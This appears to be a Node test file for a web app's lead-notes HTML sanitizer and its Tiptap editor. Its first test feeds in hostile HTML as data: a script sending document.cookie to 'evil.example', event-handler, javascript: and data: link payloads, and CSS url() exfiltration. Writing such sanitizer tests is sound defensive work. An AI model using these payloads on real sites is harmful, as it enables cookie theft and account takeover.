// The lead card's formatted Notes (2026-11-16).
//
// What each test holds:
//   - a hostile note is stripped: no scripts, event handlers, javascript: or data: links, frames,
//     images, classes, ids, or styles beyond the console's own fonts and the toolbar's sizes;
//   - the editor's own formatting survives the sanitizer, in the exact shape Tiptap writes it;
//   - a plain-text note from before this opens unchanged, line breaks included, and is stored as is;
//   - a save never blanks a stored note;
//   - every lead the browser gets has its notes sanitized, and nothing else reads lead notes.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, readdirSync, statSync } from 'node:fs';
import { join, relative, sep } from 'node:path';
import { fileURLToPath } from 'node:url';
import { NOTE_FONTS, NOTE_SIZES, isHtmlNote, noteIsBlank, noteToEditorHtml, noteToText, plainToHtml } from '../src/lib/notesHtml.ts';
import { parseNoteInput, sanitizeNote, withSanitizedNotes } from '../src/lib/notesSanitize.ts';

const SRC = fileURLToPath(new URL('../src', import.meta.url));
const read = (rel) => readFileSync(join(SRC, rel), 'utf8');

test('a hostile note is stripped', () => {
  const hostile = [
    '<p>Call back <script>fetch("https://evil.example/?c="+document.cookie)</script>Tuesday',
    '<img src=x onerror="alert(1)"><b onclick="alert(2)">bold</b>',
    '<a href="javascript:alert(3)">js</a> <a href="JaVaScRiPt:alert(4)">js2</a> <a href="data:text/html,<script>alert(5)</script>">data</a>',
    '<a href="//evil.example">rel</a> <a href="https://ok.example" onmouseover="alert(6)">ok</a>',
    '<iframe src="https://evil.example"></iframe><style>body{display:none}</style>',
    '<span style="font-family: var(--font-hanken); background: url(https://evil.example/x)">x</span>',
    '<span style="font-family: Comic Sans MS">y</span><span style="font-size: 400px">z</span>',
    '<p class="c" id="i" style="position:fixed">w</p><svg onload="alert(7)"></svg></p>',
  ].join('');
  const out = sanitizeNote(hostile);
  for (const bad of [/<script/i, /cookie/, /onerror/i, /onclick/i, /onmouseover/i, /onload/i, /javascript:/i, /data:/i, /<img/i, /<iframe/i, /<style/i, /<svg/i, /display:none/, /background/, /Comic Sans/, /400px/, /class=/, /id=/, /position/, /href="\/\/evil/]) {
    assert.ok(!bad.test(out), `${bad} survived: ${out}`);
  }
  // The words stay; only the markup goes.
  for (const kept of ['Call back', 'Tuesday', 'bold', 'js', 'ok', 'x', 'y', 'z', 'w']) assert.ok(out.includes(kept), kept);
  assert.match(out, /<a href="https:\/\/ok\.example" target="_blank" rel="noopener noreferrer nofollow">ok<\/a>/);
  assert.match(out, /<span style="font-family:var\(--font-hanken\)">x<\/span>/);
  // A sanitized note sanitizes to itself.
  assert.equal(sanitizeNote(out), out);
});

test("the editor's own formatting survives, in the shape Tiptap writes it", () => {
  const fonts = NOTE_FONTS.map((f) => `<span style="font-family: ${f.css}">${f.id}</span>`).join(' ');
  const sizes = NOTE_SIZES.map((z) => `<span style="font-size: ${z.css}">${z.id}</span>`).join(' ');
  const html =
    '<h2>Visit</h2><h3>Tuesday</h3>' +
    '<p><strong>Bold</strong> <em>italic</em> <u>under</u> <a target="_blank" rel="noopener noreferrer nofollow" href="https://riveraheatingair.com">site</a> ' +
    '<a href="mailto:luis@example.com">mail</a> <a href="tel:+14075550142">call</a></p>' +
    '<ul><li><p>one</p></li></ul><ol><li><p>two</p></li></ol>' +
    `<p>${fonts} ${sizes} <span style="font-family: var(--font-dm-mono); font-size: 16px">both</span><br>next</p>`;
  const out = sanitizeNote(html);
  for (const kept of ['<h2>Visit</h2>', '<h3>Tuesday</h3>', '<strong>Bold</strong>', '<em>italic</em>', '<u>under</u>', '<ul><li><p>one</p></li></ul>', '<ol><li><p>two</p></li></ol>', '<br />', 'href="mailto:luis@example.com"', 'href="tel:+14075550142"']) {
    assert.ok(out.includes(kept), `${kept} lost: ${out}`);
  }
  for (const f of NOTE_FONTS) assert.ok(out.includes(`font-family:${f.css}`), f.id);
  for (const z of NOTE_SIZES) assert.ok(out.includes(`font-size:${z.css}`), z.id);
  assert.match(out, /<span style="font-family:var\(--font-dm-mono\);font-size:16px">both<\/span>/);
  // A pasted <b> and <i> become the editor's own tags.
  assert.equal(sanitizeNote('<p><b>a</b><i>b</i></p>'), '<p><strong>a</strong><em>b</em></p>');
});

// Recorded from the editor itself (2026-11-16, Tiptap 3.32.2 in the browser): what getHTML() gave
// for a heading, a bold line in DM Mono at Large, a bulleted list, a link on selected text, and a
// mail link put in with nothing selected. It must come through the sanitizer whole.
const RECORDED = [
  '<h2>Owner is Luis.</h2><p><span style="font-family: var(--font-dm-mono); font-size: 16px;"><strong>Prefers mornings.</strong></span></p><p></p><ul><li><p>Quoted &lt;500 &amp; sign.</p></li></ul><p></p>',
  '<p>Owner is Luis.</p><p>Prefers mornings.<a target="_blank" rel="noopener noreferrer nofollow" href="mailto:luis@example.com">mailto:luis@example.com</a></p><p></p><p><a target="_blank" rel="noopener noreferrer nofollow" href="https://riveraheatingair.com">Quoted</a> &lt;500 &amp; sign.</p>',
];

test('what the editor really writes comes through the sanitizer whole', () => {
  const norm = (h) => h.replace(/style="([^"]*)"/g, (_, v) => `style="${v.replace(/\s+/g, '').replace(/;$/, '')}"`).replace(/<a [^>]*href="([^"]+)"[^>]*>/g, '<a href="$1">');
  for (const html of RECORDED) {
    const out = sanitizeNote(html);
    assert.equal(norm(out), norm(html), out);
    assert.equal(noteToText(out), noteToText(html));
  }
});

test('a plain-text note from before opens unchanged, line breaks included, and is stored as is', () => {
  const old = 'Owner is Luis.\nPrefers mornings.\n\nQuoted <500 for the van wrap & sign.\r\nCall back Tue';
  assert.equal(isHtmlNote(old), false);
  // Stored exactly as it is: neither the read nor the write path rewrites it.
  assert.equal(sanitizeNote(old), old);
  assert.equal(withSanitizedNotes({ notes: old }).notes, old);
  // The editor opens it line for line, every character as text, the blank line kept.
  assert.equal(
    noteToEditorHtml(old),
    '<p>Owner is Luis.</p><p>Prefers mornings.</p><p></p><p>Quoted &lt;500 for the van wrap &amp; sign.</p><p>Call back Tue</p>',
  );
  // Read back as text, it is the same note (line endings as \n).
  assert.equal(noteToText(noteToEditorHtml(old)), old.replace(/\r\n/g, '\n'));
  // A plain note that looks like markup is still only text: nothing in it runs.
  assert.equal(plainToHtml('<script>alert(1)</script>'), '<p>&lt;script&gt;alert(1)&lt;/script&gt;</p>');
});

test('a save never blanks a stored note', () => {
  for (const v of [undefined, null, '', '   ', '<p></p>', '<p> </p><p></p>', '<p><br></p>', '<p><script>x</script></p>']) {
    assert.deepEqual(parseNoteInput(v), { ok: true, notes: undefined }, JSON.stringify(v));
  }
  assert.deepEqual(parseNoteInput('<p>Call <strong>Tue</strong></p>'), { ok: true, notes: '<p>Call <strong>Tue</strong></p>' });
  assert.deepEqual(parseNoteInput('plain words'), { ok: true, notes: 'plain words' });
  assert.equal(parseNoteInput(42).ok, false);
  assert.equal(parseNoteInput('x'.repeat(100_001)).ok, false);
  assert.equal(noteIsBlank('<h2></h2><ul><li><p></p></li></ul>'), true);
  // The route stores only what the parser returns; patchLead writes nothing for undefined.
  const route = read('app/api/leads/route.ts');
  // With the lead's id since 2026-11-18: a note's images are held to that lead's own files.
  assert.match(route, /const note = parseNoteInput\(body\.notes, body\.id\);/);
  assert.match(route, /notes: note\.notes,/);
  assert.match(read('lib/leadQueue.ts'), /if \(patch\.notes !== undefined\) next\.notes = patch\.notes;/);
  // The card's Save is off for a blank note.
  assert.match(read('components/leads/LeadModal.tsx'), /disabled=\{busy \|\| noteIsBlank\(notes\)\}/);
});

test('every lead the browser gets has its notes sanitized', () => {
  const route = read('app/api/leads/route.ts');
  assert.match(route, /leads: leads\.map\(withSanitizedNotes\)/);
  assert.match(route, /return NextResponse\.json\(\{ lead: withSanitizedNotes\(updated\) \}\);/);
  assert.match(read('app/api/leads/scan/route.ts'), /return NextResponse\.json\(\{ lead: withSanitizedNotes\(updated\) \}\);/);
  const stored = { notes: '<p>hi<script>x</script></p>', other: 1 };
  assert.deepEqual(withSanitizedNotes(stored), { notes: '<p>hi</p>', other: 1 });
});

// Where lead notes are read (2026-11-16): the card, the PATCH route and patchLead. The close wizard,
// the carryover to a client, Client Lead Cards (the same card), exports and search read none. A new
// reader must read them as HTML (noteToText for plain text) and join this list.
// The Script tab (2026-11-17) shows them read-only in Opening the sale, through noteToText as plain text.
// lib/leadActivity.ts (2026-11-18) took the route's "Notes updated" rule: it compares the stored note
// with the new one and never shows either.
const NOTE_READERS = ['components/leads/LeadModal.tsx', 'components/leads/ScriptTab.tsx', 'lib/leadActivity.ts', 'lib/leadQueue.ts'];

function walk(dir) {
  return readdirSync(dir).flatMap((n) => {
    const p = join(dir, n);
    return statSync(p).isDirectory() ? walk(p) : /\.(ts|tsx)$/.test(n) ? [p] : [];
  });
}

test('nothing else reads lead notes', () => {
  const readers = walk(SRC)
    .filter((f) => /\b(lead|existing|updated|prev|next|patch|l)\.notes\b/.test(readFileSync(f, 'utf8')))
    .map((f) => relative(SRC, f).split(sep).join('/'))
    .filter((f) => !f.startsWith('lib/notes') && !f.startsWith('components/leads/NotesEditor') && !/meeting|calendar/i.test(f));
  assert.deepEqual(readers.sort(), [...NOTE_READERS].sort());
});

test('the editor uses only fonts the console loads, and no Google font', () => {
  const layout = read('app/layout.tsx');
  for (const f of NOTE_FONTS) assert.ok(layout.includes(`variable: '${f.css.slice(4, -1)}'`), `${f.id} is loaded by the layout`);
  const editor = read('components/leads/NotesEditor.tsx');
  assert.ok(!/next\/font\/google/.test(editor));
  assert.match(editor, /heading: \{ levels: \[2, 3\] \}/);
});
